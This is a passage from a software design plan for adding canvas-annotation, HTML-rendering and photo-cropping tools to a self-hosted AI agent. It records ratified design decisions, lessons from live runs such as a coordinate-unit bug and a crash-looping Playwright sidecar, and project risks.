  `raw.githubusercontent` path returns a **131-byte LFS pointer** that loads as a
  confusing runtime error; the checksum turns that into a loud build failure instead.
- If the model is absent the route fails cleanly, `crop_regions` falls back to vision
  grounding **and says so in the result** — degrading quietly would reintroduce exactly
  the silent undercount the detector exists to prevent.
- Still zero new backend dependencies and zero new containers.

### W7 — `render_html`, the standalone caller of §3b ✅ (retired into `canvas`, FIGURE_TOOL_PLAN F2)
- `agent/htmltools.py` + the `render_html.tool` sidecar: one call renders model-authored
  HTML and shows it, persisted as a `provenance="html"` chat image so `analyze_image` can
  resolve it by id in later turns. `HTML_RENDER_BUDGET` in `loop.py` caps it per turn — one
  counter, since the optional `look` only ever happens inside a render call.
- The sidecar gained **measure-and-fit**: omit `height` and the page is measured, then
  clipped to its own content box. Clipping, not resizing the viewport to the measurement —
  that was tried first and does not converge, because a `height:50vh` block halves on every
  pass and leaves a band of empty ground (measured live: a 200px image with 100px of it
  empty, and `clipped` reporting False). A clip cannot leave a band: the captured region IS
  the content box. The cost is that `vh` resolves against a fixed probe viewport, a poor unit
  for a content-sized card. Content past the cap sets `clipped`, which the tool reports.
- Two properties make the output readable by a VISION model, not just by the owner: it renders
  **opaque** (a transparent PNG flattens onto an unknown color downstream and light text
  disappears) and at **2x** (every vision path downscales to a 2048px long side first).
- Both size caps moved onto the OUTPUT image (after `scale`), and the response now reports the
  PNG's own dimensions from its header — the card sets its frame's aspect-ratio from those, so a
  disagreement would crop the picture.
- Grounds are named (`dark`/`light`) and are the PWA's own `--surface` tokens, never a color
  string from a caller. See DESIGN.md "`render_html` renders — one frame, not two" for why that
  and the measured height are the same requirement wearing two hats.
- The canvas path is untouched: it passes an explicit height and `transparent=True`, and both
  the text color and the margin-collapse fix are confined to the measured branch.

### W6 — On-box validation and tuning
- L1 end-to-end on real owner photos; L2 (blank canvas) exercised and honestly
  characterized — this is the **experiment lane**, and "it draws poor characters" is a
  valid, recorded outcome, not a defect to fix.
- Budget tuning (looks, calls, crop cap); the grid-overlay A/B (§6.3) **only if** aiming
  proves to be the bottleneck.

---

## 9. Explicitly not now

- **Plotting ops** (`axes`, `plot_series`) — when this was written, `render_chart`/`render_bars`
  drew an interactive Chart/Table/Stats card and a plot op would have duplicated them. Since
  their retirement (2026-12-15) a chart is a `canvas` page drawn in HTML and inline SVG, which
  still needs no plot op. If
  *annotating* a chart ever comes up, the answer is a `from_chart` source, not a plot op.
- **Images inside tool results** (the model seeing its own render in-context) — a real
  adapter/loop gap; the `agent.vision` detour is the answer here (§6.2).
- **Mid-turn tool arming** — `TOOL_CATALOG_PLAN` mode (a), explicitly gated there as
  unresolved. The tool array is computed once per turn *before* the step loop
  (`loop.py:951-953`), so tools armed by opening a canvas would only appear on the
  owner's *next* message.
- **A canvas subagent.** Structurally impossible today: `spawn.py:_clamp` computes
  `persona_tools & parent_tools`, so jerv must itself hold the tools for a child to
  hold them — and `schemas_for`/`allowed_names` share one `_admits`, so holding means
  showing. There is no "allowed but not shown" state. Children also return text only.
- `ellipse`, `restyle`, polygons, bezier/freehand, gradients, opacity, layers/z-order,
  groups, rotation; more than one font family; any hex color.
- An interactive canvas view in the PWA (pan/zoom/edit); SVG/PDF export; a save/share
  button (none exists anywhere in the app today — "save" is a native long-press).
- Canvas on `curator` — jerv only, matching every other media tool.
- Blob GC/retention for crops — pre-existing gap, not this plan's to fix.

---

## 10. Decisions — all five ratified by the owner, 2026-08-16

| # | Decision | Chosen |
|---|---|---|
| 10.1 | Publish verb | **Separate `show_canvas`** (reopened 2026-12-15: `show: true` on `canvas`, FIGURE_TOOL_PLAN) |
| 10.2 | Scene home | **`ToolArtifactRepo`** |
| 10.3 | Model allowlist | **`qwen3.8-27b` + `qwen3.8-27b-q4` only** |
| 10.4 | Loop budget | **3 looks / 10 calls / 12 crops** |
| 10.5 | W4 interim fallback | **None — the lane waits for `image_set`** |
| 10.6 | HTML lane | **Full browser sidecar (real CSS)** |
| 10.7 | `image_set` GUI gate | **B — source photo + filmstrip** |

**10.1 — separate `show_canvas` verb.** Follows the rule stated at
`agents.py:181,228` (*"show/remove stay SEPARATE (distinct shapes)"*) and the
`research_report`/`external_video` precedents. The in-tree counter-precedent —
`compare_images` uses `show: true`, default true — was weighed and set aside on the
grounds that `compare_images` is single-call (call → done → show) whereas a canvas is
multi-call, so a default-true boolean spams a card per intermediate draft and a
default-false one gets forgotten. Reversible in W3 at the cost of one sidecar rewrite.

**10.2 — `ToolArtifactRepo`.** Session-scoped, RLS-firewalled, blob-backed, already
domain-stamped by `domain_for_session` (`tool_artifacts.py:32-44`), upsert-on-
`source_url`. Decisive factor: it houses **both** lanes in one place, and the
blank-canvas lane is explicitly in scope. `turn_attachments.analysis` was the runner-up
— it inherits the photo's firewall by construction, which is a tighter security story —
but it has no home for a blank canvas and its `set_analysis` also flips
`has_extracts=True`, video-shaped semantics that would make a canvas falsely claim OCR
extracts.

**10.3 — the two Qwen3.8 vision twins only.** Same weights, same repo, same projector,
so **one W0 probe qualifies both**. Everything else is hidden, including
the `qwen3-vl-30b` entries (not probed; and 30B-A3B's
~3B active parameters are the weakest architecture here). Extending the list is a
deliberate act requiring that model's own convention check.

**10.4 — 3 looks / 10 calls / 12 crops** (raised from the drafted 2/6/12). The owner
chose the looser ceiling explicitly to serve the experimental blank-canvas lane, where
the model cannot predict its own output and needs room for aim → draw → check → fix →
check. See §6.2 for why the ceiling still sits where repair rounds saturate.

**10.5 — no interim fallback for the crop lane.** Single-region `crop_region` (N calls
→ N durable cards, shippable today with zero frontend change) was declined in favor of
waiting for the one-call `image_set` gallery. **Consequence: W4 is hard-blocked on the
three-mock GUI gate, and W5 is blocked behind W4.** Mitigation in §11.4.

**10.7 — the crop gallery is variant B** (`docs/mocks/image-set-b-filmstrip.html`, the
binding spec; A and C retained as the record). The source photo stays visible with each
crop's region boxed on it, above a horizontally scrolling filmstrip. Chosen over the
denser grid (A) and the provenance-labeled list (C) because it answers *"where in the
photo did this come from?"* without a tap — which matters precisely because VLM
grounding mis-boxes and undercounts silently, and a wrong crop is only obvious next to
the region it claims to be. Accepted costs: the tallest card of the three, and the
source image repeats content already in the chat above it.

**10.6 — the HTML lane is a real browser, and the renderer is a general service.** The
zero-dependency PyMuPDF `Story` option was evaluated with working renders of both what
it does and what it silently drops (§3b) and rejected: flow layout is not what a model
writing CSS expects. The owner chose the Chromium sidecar, and then made the sharper
call that the render path should be **general-purpose rather than canvas-owned**,
because getting an image back is precisely what removes the risk of model-authored
markup and components. That reframing is why §3b is its own section: the canvas is the
first consumer of a capability the box now has, not the owner of a private detail.
Accepted costs, stated plainly: a third browser container (~1GB, idle-unloading), and
a block edit means regenerating that block's markup rather than moving an element —
though the block's *rect* still moves by id, which is why `html` is an op.

---

## 10b. What the first live annotation taught us (2026-08-17)

The lane works end to end on real hardware: two water bottles on a 4080×3072 phone
photo, each boxed accurately and labeled. Two defects only a real run could surface,
both fixed:

**The `look` answered in the wrong units.** The vision model replies in its own
normalized 0–1000 base; `_look` returned that prose verbatim, so the agent asked for
pixels and got normalized numbers with nothing saying which. The reasoning trace is
unambiguous — it read `[508, 222, 119, 454]` against a 4080×3072 photo, judged it
*"suspicious… relative values or misreadings"*, threw the answer away and eyeballed the
photo itself. It recovered (it is a vision model on the turn, so it can see the
attachment) but that is luck, not design, and it wasted the look. `_look` now runs the
reply through `grounding` and restates every box in the canvas's own pixels. The irony
worth recording: the conversion module was already written, measured and pinned — the
look simply never called it.

**Defaults were absolute where they should have been proportional.** 3px stroke and
28px text are right for a ~1024px sheet and nearly invisible on a 4080px photo rendered
down to the 2048px cap. Defaults now scale with the canvas long edge (≈10px stroke,
≈49px text at 4080), with the old values as floors so a blank sheet is byte-identical
and an explicit `size`/`width` from the model always wins.

**The crop lane works, and taught two more.** "Export each water bottle" cut two correct
crops (269×771 and 489×1395) and rendered the variant-B card as designed. Two fixes fell
out. First, `vision_read_spec` returns a `"provider:model"` SELECTOR while the grounding
table is keyed on the BARE served model — so resolving with the selector refused every
request from a conversation carrying a model pick, which is every canvas conversation,
since the pick is what arms the tools. It only escaped notice because the owner had
switched the global route instead of using a per-conversation override. Second, the
filmstrip used `object-fit: cover`, and a crop is rarely square — a bottle cuts to about
1:2.9, so a square frame showed the middle third and the owner saw a band of label where
they asked for a bottle. The crop was right and the thumbnail misrepresented it; it now
letterboxes with `contain`. The card also framed itself twice — `ToolView` already wraps
every registered component in a `.tool-view`, and `ImageSet` added a second, nesting the
card inside itself. It was the only component in the registry doing so.

**The HTML lane never ran at all — the sidecar was crash-looping.** Every `html` block
came back as `failed: 1` with `htmlrender.unreachable [Errno -3] Temporary failure in
name resolution`, which read like a compose/network defect: the `render` network is
declared `internal: true`, the api joins five networks, and the obvious suspicion was a
missing attachment. It was none of that. `GET /logs/htmlrender` showed the container
dying on import with `ModuleNotFoundError: No module named 'playwright'`, restarting
under `unless-stopped`, and never holding a DNS record — so the api's resolution failure
was a *symptom three layers downstream of the cause*. The base image is the reason:
`mcr.microsoft.com/playwright/python` installs the driver into a throwaway virtualenv
purely to download the browsers into `/ms-playwright`, then **deletes the venv**
(verified against upstream's `Dockerfile.noble` and by running `python -c "import
playwright"` in the pulled image). It ships browsers, not a driver. The Dockerfile now
installs `playwright` itself, pinned to the image tag. (Since 2026-11-01 the browser it
launches is the pinned stable Chrome from `deploy/chrome/`, not the image's bundled one;
see `../reference/SERVICES.md` *Pinned Chrome*.)

The lesson worth more than the fix: **a sidecar that cannot start is indistinguishable
from a sidecar that is not addressable**, and the graceful degradation designed in §3b
(one failed block, canvas intact) worked so well that it hid a totally dead service
behind a plausible-looking network error. So the Dockerfile now ends with a build-time
guard — `import server`, then launch and close Chromium — which turns this class of
failure from a silent runtime crash-loop into a loud build failure on the box, where
`update-inner.sh` builds the image. Verified by building the fixed image and rendering a
flexbox + `border-radius` block end to end: exactly the layout PyMuPDF `Story` dropped
in §3b, correct in 5.7 KB of PNG.

**Not a defect, but the number to watch:** the turn cost. Per ReAct step (as measured
2026-08-17) the model
re-pays a ~35–39k-token prefill (the tool block dominates), so steps run 1–5 minutes on
the Q4 twin and the first annotation took roughly eight. The canvas did not cause this —
jerv was already at 41 tools — but the canvas is where it hurts most, because the loop
is multi-step by design. This is the strongest argument yet for `TOOL_CATALOG_PLAN`'s
deferred-tool work, and it belongs in W6's tuning rather than here.

## 11. Risks

1. **W0 finds the convention isn't what any doc says.** Most likely outcome is `0–1000`
   per the cookbook, but 3.8 documents nothing and the Qwen3-VL docs disagree with
   themselves. Mitigated by measuring before building, and by `grounding.py` refusing
   on unknown models rather than guessing.
2. **Grounding under-performs the OSWorld number on the owner's actual photos.**
   OSWorld is GUI screenshots — high-contrast, axis-aligned, synthetic. A cluttered
   garage photo is a different distribution. The fixture set in W0 should include real
   owner-style photos, not just clean test images.
3. **The blank-canvas lane disappoints.** Expected, accepted, and explicitly the
   owner's call to build anyway. The risk to manage is scope creep *in response* to
   disappointment — W6 records the outcome rather than opening an optimization project.
4. **W4's mock gate stalls the crop lane — and by decision §10.5 there is no fallback,
   so the lane simply waits.** W5 (faces) sits behind W4, so a stalled gate stalls both,
   and "export individual images of faces" is one of the three original asks. The
   cheapest unblock is process, not code: **run the three `image_set` mocks early, in
   parallel with W1/W2**, so the gate is cleared before W4's backend is ready rather
   than after. Keep W4 off the critical path for L1.
5. **Permanent crop storage.** No GC exists anywhere; 12 crops per call is bounded but
   monotonic. Flagged, not fixed here.
6. **The template trap eats conversation history** and gets misattributed to this
   feature. W0 checks it first, deliberately.
